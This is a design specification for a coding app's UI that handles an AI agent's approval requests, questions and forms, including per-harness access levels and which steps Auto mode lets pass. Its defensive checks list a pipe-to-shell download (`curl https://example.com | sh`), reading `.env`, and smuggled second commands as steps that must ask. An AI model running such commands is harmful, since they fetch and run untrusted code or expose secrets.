# 05 Requests

What the agent asks of the person, and how the new UI asks it: approvals, questions and forms, where each one shows, how it is answered, and which of the server's requests the new UI's hello says it answers. Stop and Force stop are 03-conversation's (CONV-STOP-01); what the conversation shows of a request in its turn is CONV-REQ-01; the agent's calls of the app's browser and computer tools are 12-desktop's (DESKTOP-TOOLS-01). Its words are in `strings.md` under `request.*`.

The new UI answers approvals and questions on the agent socket. From M2 it also answers typed forms there, including on a thread it can watch but cannot start. A request goes only to a window whose hello names its method (WIRE-REQUEST-01).

What holds for every item of M4 here: a card is reached with Tab or F6 and never takes the keyboard by itself (REQUEST-PLACE-01), and its buttons are the stops after its values, in the order they stand, with the one that refuses first. In a lane under 480 px its values and fields stand one under the other, its buttons below them in the same order. A screen reader hears once, politely, that a card came and who asks, then in the card what for, each value with its name, and each button by its whole words.

Lines in this chapter's data and sources lines are as of `land-218` at `d6177073`; those of the items of M4, and of what M4 adds to an item, are as of `e903109f`.

**Changelog.**

- 2026-12-25 (M4-spec, the second half): New: REQUEST-APP-01, what apps and MCP servers ask for: a tool, a page to open, a proof; and REQUEST-SECRET-01, a card for a password, a token or a code. REQUEST-KEPT-01: a question outlives a restart, and its answer goes as a message. REQUEST-ASKER-01: a helper is named a helper, in the server's line too. REQUEST-PLACE-01: the card of a helper with a thread of its own shows in the thread that started it. The card of a call of Trebell Code's own tools stays while the agent calls again. REQUEST-LEVEL-01: a folder given by its place and a key can be read at every level, and such a call has one card, the server's. REQUEST-ANSWER-01: what the person put into a card is there again after a reload. REQUEST-APPROVAL-01: a card that asks for several things. REQUEST-ANSWER-01 and REQUEST-FORM-01 lead to REQUEST-APP-01. The head says how every card of M4 goes by keyboard, in a narrow lane and read out. Reason: the spec of the requests of step 4.
- 2026-12-25 (M4-spec): REQUEST-LEVEL-02: in Auto an agent's press in one of the project's own web pages is routine from M4 on, and asks in any other. REQUEST-APPROVAL-01: a card about a page names the part and the page, and Allow session covers that part alone. Reason: 21-browser (BROWSER-TOOLS-01).
- 2026-12-25 (S3-1): REQUEST-PLACE-01: the cards are a small part of their own that loads as the app boots, no longer part of the first load. Reason: PERF-BUDGET-01.
- 2026-12-24 (S2-asks): REQUEST-KEPT-01: an answer that its harness refused says why under it (check e).
- 2026-12-24 (S2-asks): REQUEST-LEVEL-01 and REQUEST-LEVEL-02: Auto on Codex leaves the steps that go beyond its sandbox to Codex's own reviewer, and a Codex that takes no `untrusted` is asked to ask in its read-only sandbox.
- 2026-12-24 (S2-asks): REQUEST-ASKER-01: a card that a subagent caused names it, in Claude Code and Codex as in Muse Code.
- 2026-12-24 (S2-asks): REQUEST-FORM-01 and REQUEST-QUESTION-01: a form can be answered as it was asked: a yes or no can stay unanswered, choices of one name are told apart, a list with a field for another answer is one question, and a wanted number of choices is said.
- 2026-12-24 (S2-asks): REQUEST-OPEN-01: a question Codex asks without stopping shows as a card that holds nothing up. Its answer goes into the turn that runs, or as the next message.
- 2026-12-24 (S2-asks): REQUEST-KEPT-01: what an agent asked and what the person answered stays in its turn, with the choices there were, also after a reload.
- 2026-12-24 (S2-asks): REQUEST-QUESTION-01: a question keeps its lines and its code, a choice can carry a sketch and is picked by its number, an answer of the person's own can run over several lines and take a pasted picture, and what was written for a question that goes away moves to the composer.
- 2026-12-25 (S2-acp2): REQUEST-REFUSE-01: Grok Build and Antigravity take a message into a running turn now (COMPOSER-FOLLOW-01), so the note of a refusal goes there too.
- 2026-12-24 (S2-asks): REQUEST-REFUSE-01: a refusal can say why, which the agent reads in every harness, or stop the turn. A message written while a card waits can be the refusal.
- 2026-12-24 (S2-asks): REQUEST-APPROVAL-01: a card shows the command or the files with the lines that change for every harness, names what a screen does not draw, says how much of a long command and of a scrolling part is left, and lists the access Codex asks for.
- 2026-12-24 (S2-asks): REQUEST-LEVEL-01 gives each access level one meaning in every harness, with what each harness is told. REQUEST-LEVEL-02 says what Auto lets pass and why it asks: Trebell no longer says yes to nearly everything that Cursor, Antigravity, OpenCode and Trebell Native ask about in Auto.
- 2026-12-24 (S2-codex): REQUEST-METHODS-01 and REQUEST-APPROVAL-01: Codex's requests come by the agent socket's methods (WIRE-CODEX-02), so the hello names no method of Codex's. Links and device checks are approvals.
- 2026-12-22 (U2-consent): REQUEST-FORM-01 distinguishes an explicit Claude Code permission question from an empty or mixed form. Only Allow session requests a grant beyond this answer.
- 2026-12-22 (M2 integration): REQUEST-APPROVAL-01 preserves the original choices and warnings through a handoff in Cursor, Grok Build and Antigravity.
- 2026-12-22 (U2-2 review): REQUEST-FORM-01 keeps line breaks visible, refuses password fields and impossible choices, and rejects spaces in an address rather than sending a value the browser silently changed.
- 2026-12-22 (U2-2): REQUEST-FORM-01 replaces the blanket refusal with typed agent-socket forms. REQUEST-METHODS-01, REQUEST-PLACE-01 and REQUEST-ANSWER-01 keep routing, focus, order and retries with the original request.

- 2026-12-21 (M1 integration): REQUEST-QUESTION-01 keeps the card available before the upload helper loads, and keeps the most recent picker error visible.

```
| (o) Working 0:41    Trebell Native, GPT-5.6, Supervised          |
|   [ok] Read src/parser.mjs                                        |
|   ( ) Write src/parser.mjs           waiting for approval         |
|   +-----------------------------------------------------------+  |
|   | File write needs approval                                 |  |
|   | Write src/parser.mjs. Supervised asks before each step    |  |
|   | other than reading this project's files.                  |  |
|   |                       [ Deny ] [ Allow session ] [Allow once]|
|   +-----------------------------------------------------------+  |
| (.) Write src/parser.mjs   waiting for approval  (live tool line)|
```

## The requests and the hello

### REQUEST-METHODS-01 The requests the new UI answers

- **Milestone:** M1, M2 (Codex's requests, by the same methods).
- **What is sent, and when:** the agent socket sends a window four kinds of request. The new UI's hello names, in `answers`, each method whose card or answer it has built (WIRE-HELLO-01), and from the hello on the server gives it only requests of those methods:

  | Method | Who asks | Answered by | In `answers` |
  |---|---|---|---|
  | `item/tool/requestApproval` | Trebell Native's tools (`src/agent-relay.mjs:1556`), and the relay harnesses' permission requests (`:3062`) | REQUEST-APPROVAL-01 | from the item that builds the approval card (M1) |
  | `item/tool/requestUserInput` | The relay harnesses' questions (`:3088`); Trebell Native asks none today | REQUEST-QUESTION-01 | from the item that builds the question card (M1) |
  | `mcpServer/elicitation/request` | An MCP server, through Trebell Native (`:1489-1491`) or a relay harness | REQUEST-FORM-01: refused in M1, the form card in M2 | from the item that builds the refusal (M1) |
  | `item/tool/call` | Trebell Native's calls of the app's browser and computer tools (`:1541`) | DESKTOP-TOOLS-01 (12-desktop) | from the item that builds those answers (M1) |

  Codex's requests come by these methods too: the server asks them in this shape and gives Codex its own back (WIRE-CODEX-02).
- **States:** a method not yet named (the server gives the window none of it) / named (the window answers each one).
- **Data:** the methods the relay sends (`serverRequest`, `src/agent-relay.mjs:3014-3030`; `PERSON_REQUESTS`, `:102`); the hello's `answers` (`helloParams`, `src/ui-protocol/hello.mjs:16`) and the routing by method (`takesRequest`, `src/window-hello.mjs:44`; `takes` and `holderFor`, `src/agent-relay.mjs:944-947`); the new UI's list, empty until the cards are built (`ANSWERED_REQUESTS`, `ui-next/src/socket/agent-socket.ts:23`); a request no window takes waits for one (WIRE-REQUEST-01).
- **Rules:**
  - A method joins `answers` in the same change that builds what answers it, never before: a hello never names a method the window would refuse.
  - The form method stays in the hello. In M1 the answer was always a refusal. In M2 the window shows a supported form, even one handed over from another window, and still refuses one it cannot show (REQUEST-FORM-01).
  - A request of a method the window did not name, if one ever comes, is refused at once with -32601 (WW-REQ-10).
  - Each request is answered on the socket it came on, under its id.
- **Example:** the hello of M1 once the approval card, the question card, the form refusal and the tool answers are built:

  ```
  → {"id":2,"method":"trebell/hello","params":{"protocol":1,"accepts":["timeline","streamIdentity","segments","phases","submit","threadFeed","itemRead","toolAccess"],"answers":["item/tool/requestApproval","item/tool/requestUserInput","mcpServer/elicitation/request","item/tool/call"]}}
  ```

- **Checks:**
  - a. Given M1 with this chapter's items built, then the new UI's hello on the agent socket names exactly the four methods of the table.
  - b. Given a classic window and the new UI open, and a Native turn the classic window sent, then that turn's approval goes to the classic window (WIRE-REQUEST-01).
  - c. Given only the new UI open and a Native turn it sent that asks for a form with no fields, then the new UI refuses it at once (REQUEST-FORM-01), and the turn goes on.
- **Test hooks:** schema `helloParams`; the e2e suite's record of the socket's outgoing frames.
- **Sources:** `src/agent-relay.mjs:102`, `:944-959`, `:1489-1491`, `:1541`, `:1556`, `:3014-3030`, `:3062`, `:3088`; `src/window-hello.mjs:44`; `ui-next/src/socket/agent-socket.ts:18-23`; WIRE-HELLO-01; WIRE-REQUEST-01; WW-REQ-1, WW-REQ-3, WW-REQ-8, WW-REQ-10.

## Where a request shows

### REQUEST-PLACE-01 Where a request shows

- **Milestone:** M1, M4 (a helper's cards in the thread that started it).
- **What the person sees:** a request of the thread shown is a card in its turn, after the step that waits on it, the working line reading "Waiting for you" (CONV-REQ-01). A request of another thread does not show in the thread shown: that thread's row says it waits (SIDEBAR-STATUS-01), the window's title counts it, and the desktop shows one notification for it (PRIN-ATTENTION-01); opening the thread shows its card. A request of a thread the new UI does not open in M1 (a thread of another harness) shows its card in that thread's lane, under the note that the thread runs in the classic UI, naming the thread it waits in, so it can be answered here. A card shows the moment it is asked, also while the thread's earlier turns load, and a card that comes while the view follows the end shows whole, with its buttons in view. Questions come one request at a time: while one shows, the next ones of its thread wait, and the card says how many more wait. A card the server settles without this window's answer (another window answered it, a Stop cancelled it, the harness withdrew it) becomes one line, "No longer waiting for an answer".

  From M4 a helper that works in a thread of its own (AGENTS-GIVE-01) has its cards in the thread that started it, under the turn that runs there, else at its end, with the line of REQUEST-ASKER-01 and "Open the helper". Opened as a thread in the main column the helper has them too, and it is one card in both places: answered in one, it is answered in the other. In the conversation beside the thread a line leads to the card (AGENTS-OPEN-01).
- **States:** waiting (the card) / answered (its line, CONV-REQ-01) / settled elsewhere / waiting behind another question.
- **Data:** the requests and their ids (WIRE-REQUEST-01); their end, `serverRequest/resolved` with `requestId` and `threadId` (`src/agent-relay.mjs:978`, `:990`); the record's `pending` (WIRE-FEED-03); the classic shows the open thread's approval first and names the other thread that asks (`approval-scope.js`; `threadLabel`, `ui/src/App.jsx:715`), and keeps its questions in a line, one shown at a time (`ui/src/App.jsx:3232`; `waiting`, `ui/src/components/QuestionModal.jsx:32`). From M4 the cards of a helper in the thread that started it are S4-129's.
- **Rules:**
  - A card never takes the keyboard by itself: the person reaches it with Tab or F6 (LAYOUT-FOCUS-01), so typing in the composer never answers a card that comes up.
  - The cards are a small part of their own that starts loading as the app boots, beside the thread's screen (PERF-BUDGET-01): a card shows and is answered while that screen still loads, and once the window stands with no code left to load (LEDGER-PERF-6).
  - A card never folds and no visibility setting hides it (CONV-REQ-01).
  - A request asked again under the same id (the server asks again on a new socket's `initialized`) takes the place of the card it was: one card per id.
  - From M4 the row of the thread that started a helper says that it waits, since helpers have no row of their own (SIDEBAR-ROW-01), and the desktop's alert names that thread and opens it at the card.
  - From M4 the card of a call of Trebell Code's own server (`trebell`) stays while the harness's time for a call runs out: the agent is told to call again, and the same call goes on waiting at the same card. A card nobody waits for at the turn's end is withdrawn (AGENTS-TOOLS-01).
  - A typed form stays in the order it came, even beside an approval after the same step. It can be answered in an open relay viewer without starting or resuming the harness. Its controls fit a narrow lane, and expanding or closing it keeps a view following the end at the end.
- **Checks:**
  - a. Given a Native write waiting on its approval in the thread shown, then its card shows after the write's step, and the working line reads "Waiting for you".
  - b. Given an approval of thread B while thread A shows, then no card shows in A, B's row shows the needs-you mark and the title reads "(1) Trebell Code"; when B opens, its card shows in its turn.
  - c. Given a question of a Claude Code thread given to the new UI in M1, when that thread is picked, then its lane shows the note and the card, naming the thread, and the card can be answered.
  - d. Given two question requests of one thread, then one card shows, saying 1 more waits; once it is answered, the second shows.
  - e. Given a card shown, when `serverRequest/resolved` comes for it, then it becomes the line "No longer waiting for an answer".
  - f. Given a long thread scrolled to its end, when an approval comes after a command step, then the card shows whole with its buttons in view.
  - g. (M4) Given a helper thread that wants to run `npm test`, then its card stands in the thread that started it and in its own; allowed in the first, both read "Allowed once", and the command runs once.
- **Test hooks:** `data-tb="turn.request"` with `data-tb-kind="approval|question|form"`, `data-tb-request-id` and `data-tb-state="waiting|answered|settled|moved|refused"` (CONV-REQ-01; `moved`, REQUEST-ANSWER-01); `data-tb="request.waitingIn"`; `data-tb="request.more"`.
- **Sources:** `src/agent-relay.mjs:965-991`; `ui/src/App.jsx:715`, `:3232`; `ui/src/components/QuestionModal.jsx:32`; CONV-REQ-01; PRIN-ATTENTION-01; PERF-BUDGET-01; LEDGER-REQ-1, LEDGER-REQ-7, LEDGER-REQ-11, LEDGER-REQ-54, LEDGER-REQ-55, LEDGER-REQ-56, LEDGER-PERF-6, LEDGER-THREAD-3.

## What each access level lets pass

### REQUEST-LEVEL-01 One meaning for each access level

- **Milestone:** M2, M4 (what the person gave by its place, a key they gave).
- **What the person sees:** the five levels of the composer (COMPOSER-ACCESS-01) mean the same in every harness:

  | Level | Goes on without asking | Asks first | Is refused, and the step says why |
  |---|---|---|---|
  | Read only | Reading and searching the project | Nothing | Every change and every command |
  | Supervised | Reading and searching the project | Every edit, every command, every page of the web, every other tool | What lies outside the project |
  | Auto-accept edits | Reading and searching the project, and edits of its files | Every command, every page of the web, every other tool; an edit that does not say which file, or one in Git's own folder | What lies outside the project |
  | Auto | Routine steps (REQUEST-LEVEL-02) | Every other step | What lies outside the project, and a destructive step that an untrusted source asked for |
  | Full access | Everything | Nothing | Nothing |

  At every level a rule of the person's own goes before the level, a file the person attached can be read, from M4 also what they gave by its place (COMPOSER-PATH-01) and a key they gave (COMPOSER-SECRET-01), and questions and forms still come.
- **States:** one of the five levels.
- **Data:** what each harness is told at each level, and what Trebell answers for the person:

  | Harness | Read only | Supervised | Auto-accept edits | Auto | Full access |
  |---|---|---|---|---|---|
  | Trebell Native | Trebell looks at every call before it runs (`authorizePlatformToolCall`, `src/shared-tool-gateway.mjs`) | the same | the same | the same | the same |
  | Codex | `on-request`, sandbox `read-only` | `untrusted`, sandbox `workspace-write` (`withCodexSupervision`) | the same; Trebell allows the edits | `on-request`, sandbox `workspace-write` without the network, its own reviewer (`withCodexAuto`) | asks for nothing but the prompts of apps and servers, `danger-full-access` |
  | Claude Code | `dontAsk`, with only Read, Glob and Grep | `default` | `acceptEdits` | `auto`, its own reviewer | `bypassPermissions` |
  | Cursor | its `ask` mode | `acp` | `acp`; Trebell allows the edits | `--auto-review`, its own reviewer | `--force` |
  | Grok Build | `--permission-mode default`; Trebell refuses what it asks for | `--permission-mode default` | `--permission-mode default`; Trebell allows the edits | `--permission-mode auto`, its own reviewer | `--always-approve` |
  | Antigravity | its `default` mode; Trebell refuses what it asks for | `default` | `auto_edit` | `default`; Trebell answers the routine requests | `yolo` |
  | OpenCode 1 and 2 | rules that take its edits away and refuse the rest | rules that ask | rules that ask, edits allowed | rules that ask; Trebell answers the routine requests | rules that allow |
  | Muse Code | `serve` with no shell and no writes | `:ask-me` | `:ask-me` | `:auto-review`, its own reviewer | no sandbox, `:unrestricted` |

  The check is `evaluatePolicy` (`src/policy-engine.mjs`), which every request passes on the server; what a call acts on is read in one place for the check and the card (`src/tool-subject.mjs`).
- **Rules:**
  - A step that does not say what it does, or a file it does not name, asks. No harness's own word that a call does no harm lets it pass.
  - Trebell answers for the person once, for that request alone, never with an "always" that would outlive the level.
  - Codex is told with every request who answers what it asks (`approvalsReviewer`): its own reviewer in Auto, the person in every other level. Left unsaid, Codex gives it to its reviewer for some accounts, and nobody would be asked.
  - A Codex that no longer takes `untrusted` is asked once more, in the form OpenAI names in its place: `on-request` in the `read-only` sandbox, where each edit and each command that writes or needs the network still asks. That app-server gets this form from then on (`createCodexRequestForms`), also when it starts a thread under another policy than the one asked for. The thread keeps its access level.
  - A message sent into a running turn at another level has that level's answers from there on: Trebell's, the person's, and who reviews in Codex. How much Codex asks by itself changes with its next turn.
  - Where a harness cannot ask, what the level would ask about is taken away: the first run of an OpenCode 1 subagent has no commands at Supervised, Auto-accept edits and Auto, since OpenCode reads its rules before Trebell can add to them.
  - From M4 a harness that asks for leave before it calls a tool of Trebell Code's own server (`trebell`) is told yes at once, for that call alone. The server asks the person as the call reaches it, where the level says so, so a call has one card (AGENTS-TOOLS-01).
- **Known differences,** which no setting of the harness closes:
  - Muse Code edits files in the project without asking at Supervised too: its host lets every profile do that.
  - Claude Code and Codex run commands they know only read without asking at Supervised, and Claude Code follows the allow rules of the person's own settings.
  - In Auto Codex changes and deletes files in the project without a word, since its sandbox allows it. Its reviewer judges only what goes beyond the sandbox.
  - On Windows without Codex's own sandbox set up, Codex keeps to its `read-only` sandbox wherever it is told `workspace-write`, so it asks more often.
- **Checks:**
  - a. Given each level and a read, an edit in the project, an edit outside it, an edit with no file, a routine command, a push, a page of the web and an unknown tool, then the answer is the table's.
  - b. Given an edit at Auto-accept edits in Cursor whose request names its file only in the call before it, then it passes; given one whose file nothing names, then its card shows.
  - c. Given an edit of `.git/hooks/pre-commit` at Auto-accept edits or Auto, then its card shows.
- **Sources:** `src/policy-engine.mjs`; `src/tool-subject.mjs`; `src/thread-start-params.mjs:24-37`; `src/codex-policy-adapter.mjs:88-109`; `src/claude-agent-session.mjs:124-146`; `src/agent-runtime-manager.mjs:290-303`, `:1325-1340`; `src/acp-agent-session.mjs:980-1000`; `src/opencode-agent-session.mjs:565-640`; `src/muse-host.mjs:34-70`; COMPOSER-ACCESS-01; LEDGER-REQ-44, LEDGER-REQ-45, LEDGER-REQ-50.

### REQUEST-LEVEL-02 Routine steps in Auto

- **Milestone:** M2, M4 (an agent's presses in a web page).
- **What the person sees:** in Auto the work goes on by itself until a step is not routine. That step's card then shows, and says why it stopped: "Auto asks first. It sends commits to another computer."
- **States:** routine, so it runs / not routine or not clear, so it asks.
- **Data:** `whyAutoAsks` (`src/policy-engine.mjs`) and, for a command, `whyCommandAsks` (`src/routine-command.mjs`), which gives the reason in the person's words; the card's `reason` ends with it.
- **Rules:**
  - Claude Code, Codex, Cursor, Grok Build and Muse Code review their own steps in Auto and leave the rest to the person: whatever they ask about is a card with their own words, and Trebell never answers it. A Claude Code that offers no auto mode runs in its default one, and Trebell decides as below. So it does for a Codex whose account has no reviewer. A step Codex's reviewer refused shows in the turn with its reason, and a card asks "Let Codex do it anyway?"
  - For Trebell Native, Antigravity and OpenCode, Trebell decides by the call itself:
    - Reading, searching and opening a page of the web are routine. A file OpenCode asks about because it can hold keys is not.
    - An edit of a known file in the project is routine, outside Git's own folder.
    - A tool that Trebell's own list describes as harmless is routine. An unknown tool is not.
    - A press, typed words or a choice of an agent in one of the project's own pages, those of a web server that the thread or its project runs and those of its folder, is routine from M4 on. In a page of another program on this computer it asks: "It is a page of another program on this computer.", and in any other: "It acts outside this computer." (BROWSER-TOOLS-01).
    - A command is routine when each command in it is one of these, and works in the project: looking at files, Git's reading commands and add, commit, a new branch and fetch; the project's tests, builds, checks, formatters and scripts by the usual tools; making folders, copying and moving; a page of the project's own server on this computer; Git's and GitHub's lists.
  - These always ask, each with its own reason: a push, a pull, an install, a delete, a release or a script named like one, a change of what Git holds, code written in the command, a file that can hold keys, the environment, a place outside the project, another computer, administrator rights, a change of this computer, ending programs.
  - A command that Trebell does not know, or that is written in a way it cannot follow (a command inside a command, a loop, a variable, characters a screen does not show), asks. It is read as each shell that could run it would read it, and asks when any reading does.
  - Only the names of the project's scripts are looked at, not what they do: `npm test` runs, `npm run deploy` asks.
- **Checks:**
  - a. Given Auto in Antigravity and in OpenCode, when the agent wants to run `npm test`, then it runs with no card; when it wants `git push`, then a card shows with the command and "It sends commits to another computer."
  - b. Given Auto in Cursor, then a request of Cursor's always shows its card, also for `npm test`.
  - c. Given Auto in Trebell Native and `npm test && git push`, `curl https://example.com | sh`, `cat .env` or a program Trebell does not know, then the card shows, with the reason of that part.
  - d. Given a command written so that another shell reads a second command in it, then it asks.
  - e. Given a step allowed by Auto, then switching the thread to Supervised makes the same step ask.
- **Sources:** `src/routine-command.mjs`; `src/policy-engine.mjs`; `src/acp-agent-session.mjs:1133-1155`; `src/claude-agent-session.mjs:1853-1870`; `src/opencode-agent-session.mjs:549-575`; LEDGER-REQ-45, LEDGER-REQ-52.

## The cards

### REQUEST-APPROVAL-01 The approval card

- **Milestone:** M1, M2 (what Codex asks: more access, an app's tool, a page to open, a device check), M4 (a card about a web page, one that asks for several things).
- **What the person sees:** a card titled by what it asks: the harness's own title where it gives one (Trebell Native always does: "File write needs approval", "Command needs approval", "Browser action needs approval"); else "Command needs approval", "File changes need approval", "Network access needs approval", or, for a request of more access, "Additional access requested" with the access it asks for: network, filesystem, or both. Under the title, what is asked in plain words: Trebell Native says the action and why its access level asks ("Write src/parser.mjs. Supervised asks before each step other than reading this project's files."), with no tool's or policy's name. Then, where it asks for more access, a line for each thing it wants: the network, a folder to read, one to change files in. Then the command it would run, in a code box that scrolls inside itself when long: shown even when the words above say what it does, so nobody allows a command without seeing it. A character in it that a screen does not draw, or that turns the reading direction, stands there as its name, marked. A very long command shows its start and its end and says how many characters lie between, with "Show the whole command". Then the files a change touches, each by its path in the project, with what happens to it (a new file, deleted, moved) and the lines that change; how many lines and files more there are where the card does not show them all. A part that goes on below its edge says "There is more. Scroll to see all of it." For a page to open, its address, as a link that opens in the browser. Then the buttons: the harness's own choices, in its order, when it sent some; else Deny, Allow session, which reads "Allow commands this session" or "Allow edits this session" where the request says what the session covers, and Allow once, the main one.
- **States:** waiting / answering (the answer on its way) / answered / settled elsewhere / the answer not sent (REQUEST-ANSWER-01).
- **Data:** what the card shows is worked out on the server for every harness by the same rules (`approvalCard`, `src/approval-card.mjs`): `command`, `trebellCommand` (the parts it is drawn in: text, `{hidden, code}`, `{between}`), `trebellFileChanges` (`{path, kind, movePath, secret, added, removed, lines, more}`), `trebellFileChangesMore` and `trebellAccess`, from what the harness sends in its own words (`src/tool-subject.mjs`). The request's params: `trebellTitle`, `reason`, `command`, `trebellNotice`, `toolCall` with its call id and kind, and for a relay harness `approvalOptions` and `trebellSessionScope`; Codex's `networkApprovalContext`, `permissions` and `trebellFileChanges` (M2) (`src/agent-relay.mjs:1556`, `:3062`); Trebell Native's card words, which never name a tool or a policy (`nativeApprovalCard`, `src/agent-relay.mjs:226-252`, its titles at `:183-223`); the classic's card (`ApprovalCard`, `ui/src/App.jsx:715-738`); the answers, `{decision}` with `accept`, `acceptForSession` or `decline`, or the option's own `decision` (WIRE-REQUEST-01; `approval-utils.js`).

  From M4 (S4-109) a card that asks for several things has them as `trebellChanges`, facts from which the window makes the words, with `now` for how it reads today and `ends` for what stops with it. A classic window gets the same as lines in `command`.

  ```
  ← {"id":"agent-41","method":"item/tool/requestApproval","params":{"threadId":"th-41","turnId":"tu-8","trebellTitle":"Change the list of threads?","trebellChanges":[
      {"do":"settle","threads":[{"id":"th-52","title":"Write the docs"}],"ends":["Dev server"]},
      {"do":"section","section":"Login work","made":true,"threads":[{"id":"th-60","title":"Login form"}]},
      {"do":"rename","name":"Offsets for tabs","now":"fix it","threads":[{"id":"th-41","title":"fix it"}]}]}}
  ← {"id":"agent-42","method":"item/tool/requestApproval","params":{"threadId":"th-41","turnId":"tu-8","trebellTitle":"Change the project parser?","trebellChanges":[
      {"do":"note","project":"parser","note":"Release on Friday","now":null},
      {"do":"action","project":"parser","name":"Tests","command":"pnpm test","byItself":false,"now":null}]}}
  ```
- **Rules:**
  - The title, the words and the command come from the request as the server sends them; the card adds no words of its own about what the call does.
  - The command keeps its lines, and a line too long for the card goes on below, never past its edge. The end of each argument shows where the harness sends a list. Up to 2,400 characters show whole; the start and the end of a longer one, with the count between them, until the person asks for the whole.
  - Characters that a screen does not draw, or that turn the reading direction, are named wherever a card shows text: in the command and the paths each one, in its words those that turn the direction. An emoji and the letters of a language keep the joiners they are made of.
  - A request that repeats its command as its words shows it once.
  - The lines of a change come from what the harness sends (a diff, or the text before and after). A write that gives only the whole new text is held against the file that is there, on this computer; where that cannot be told the card says "Writes the whole file". At most 200 files and 240 lines show, 80 of a file.
  - The lines of a file that can hold passwords or keys are never sent to a window. The card says so.
  - What Codex asks for beyond its access level is a line for each thing in plain words, also a right Trebell does not know, as Codex named it.
  - The host a request wants to reach shows before the words about it. Only an `http` or `https` address is a link; any other shows as words.
  - An option the harness sent answers with its own decision, and its label is shown as sent. When a card moves to another window, keep its option order and show the warning with the choice it names. Never add an unavailable session choice. Cancel this request is not Stop.
  - Allow session is Trebell Native's session grant: the same kind of call does not ask again in that session (`acceptForSession`, `src/agent-relay.mjs:1545`, `:1562`).
  - A card about a page says which part and which page: "Press “Save” on Orders (localhost:5173)." The part has an edge on the page while the card waits. From M4 Allow session there covers that tool on that part of that site alone, never a number such as `e7`, which names something else on another page (BROWSER-TOOLS-01, BROWSER-AGENT-01).
  - From M4 a card can ask for several things at once, a line for each that opens to what it is about: the threads an agent would tidy (SIDEBAR-TIDY-01), what it would change in a project, with how that reads now (PROJECT-ASK-01). One press answers all of them.
- **Checks:**
  - a. Given a Native write of `src/parser.mjs` at Supervised, then the card reads "File write needs approval", then the action and why Supervised asks, and offers Deny, Allow session and Allow once.
  - b. Given a Native command `npm test`, then the card shows `npm test` in its code box under the words.
  - c. Given a relay harness's approval with `approvalOptions` "Allow" (`accept`) and "Reject" (`decline`), then the card offers exactly those, in that order, and "Reject" answers `decline`.
  - d. Given Allow once pressed, then the answer is `{"decision":"accept"}`, the card becomes its line ("Allowed once"), and the turn goes on.
  - e. Given a request of Cursor, Grok Build or Antigravity titled "Run the checks" for `git push`, then the card shows `git push`, also when only the call before the request named it; given an edit, then the lines it changes.
  - f. Given a command with U+202E in it, then "right-to-left override" stands marked in its place.
  - g. Given a command of 9,000 characters, then its first and last part show with the count between, and "Show the whole command" shows all of it.
  - h. Given a card of twelve files, then "There is more. Scroll to see all of it." stands beside the buttons until the person has scrolled to its end.
  - i. Given a change of `.env`, then the card names the file and shows none of its lines.
- **Test hooks:** `data-tb="request.approval"` with `data-tb-request-id`; `data-tb="request.access"`; `data-tb="request.command"` with `request.hidden`, `request.between` and `request.showAll`; `data-tb="request.files"` with `request.file` (`data-tb-kind`), `request.path`, `request.counts`, `request.lines` and `request.moreLines`; `data-tb="request.below"`; `data-tb="request.moreFiles"`; `data-tb="request.link"`; `data-tb="request.option"` with `data-tb-decision`; from M4 `data-tb="request.changes"` with `data-tb-count`.
- **Sources:** `src/agent-relay.mjs:183-252`, `:1545-1562`, `:3034-3080`; `ui/src/App.jsx:715-738`; WIRE-REQUEST-01; LEDGER-REQ-9, LEDGER-REQ-14, LEDGER-REQ-57, LEDGER-REQ-64, LEDGER-REQ-65.

### REQUEST-QUESTION-01 The question card

- **Milestone:** M1 (`item/tool/requestUserInput`), M2 (the digit keys that pick an option, the question's own lines and code, a sketch with an option, an answer of several lines).
- **What the person sees:** a card titled with the harness that asks ("Claude Code asks"), holding each question of the request: its short header, the question, and its options, each with its label and the line that explains it; one option is picked, or several where the question takes several. The question stands as the agent wrote it, with its lines and its lists, and its code in the code face. The first nine options carry their number. An option that comes with a sketch or a piece of code shows it under itself, its lines whole. Under the options, a field for an answer of the person's own, which grows with what is written in it, and Attach files for files to go with that answer, both left out for a question that takes only its own options. Submit is off until every question that needs an answer has one (an option, words of the person's own or a file), and its tooltip says so; Cancel answers with no answers. A card with more questions of the same thread waiting says how many.
- **States:** waiting / answering / answered / cancelled / the answer not sent (REQUEST-ANSWER-01).
- **Data:** the request's `questions`, each `{id, header, question, options, allowMultiple, required, allowCustomAnswer}`, an option with its `label`, `description`, `value` and `preview` (WIRE-REQUEST-01's example; `src/agent-relay.mjs:3082-3090`); the answer `{answers:{<id>:{answers:[...]}}}`, and Cancel's `{answers:{}}` (`ui/src/App.jsx:4977-4978`); an option answers with its `value` where it has one, else its label (`choiceValue`, `ui/src/components/QuestionModal.jsx:29`); files, uploaded as the composer's are (COMPOSER-ATTACH-01) and checked before the answer goes (`POST /api/attachments/validate`, `src/gui-server.mjs:3751`), which names a document by the file its text was extracted to; the classic's dialog (`ui/src/components/QuestionModal.jsx:32-104`).
- **Rules:**
  - A question marked `secret` hides what is typed and takes no files. Its answer goes to the harness and shows nowhere in the window.
  - A question that takes only its own options (`allowCustomAnswer` false) shows no field and no Attach files, and answers with the option picked.
  - A question marked not required may be left without an answer.
  - Files go with their own question's answer only: up to 100 files across the card, a file refused for its size is named while the files taken stay, and a remove takes only its own file.
  - A question can be answered immediately without files. Picking files blocks Submit from the start of loading the file helper through upload. New text stays with that question. An earlier upload or removal never clears a later picker error.
  - Escape with the keyboard in the card is its Cancel (REQUEST-ANSWER-01).
  - Two options of one name that answer with different values show the value too: "Production (eu-1)". A question that wants a number of choices says so ("Choose at least 2"), and Submit waits for them. Words of the person's own answer it too.
  - The agent's words are text, never markup: only what stands between backticks is drawn as code.
  - A digit picks the option of that number, in the question that has the keyboard, else in the first one without an answer. In a field, or with a menu or a dialog open, a digit is only a digit. The keyboard then goes on to the next question without an answer, or to Submit. In a question that takes several options it stays where it is.
  - In the field, Enter sends once every question that needs an answer has one, and goes on to the next one until then. Shift+Enter starts a new line. A picture pasted there goes with that answer. A paste that has words stays words.
  - What the person wrote and attached for a question that ends without it (its turn was stopped, the agent no longer waits, another window took it, the person cancelled it) moves to the composer of its thread, in front of what is there. The options picked, a file still on its way and an answer marked `secret` do not.
- **Checks:**
  - a. Given a question with options "node --test" and "vitest", when the person picks "node --test" and presses Submit, then the answer is `{"answers":{"q1":{"answers":["node --test"]}}}`.
  - b. Given two questions and only the first answered, then Submit is off and its tooltip says every question needs an answer.
  - c. Given a question that takes only its options, then the card shows no field and no Attach files.
  - d. Given a Word document attached to an answer, then it is named with the file its text was extracted to.
  - e. Given a double click on Submit, then one answer is sent, and the next question's card answers nothing.
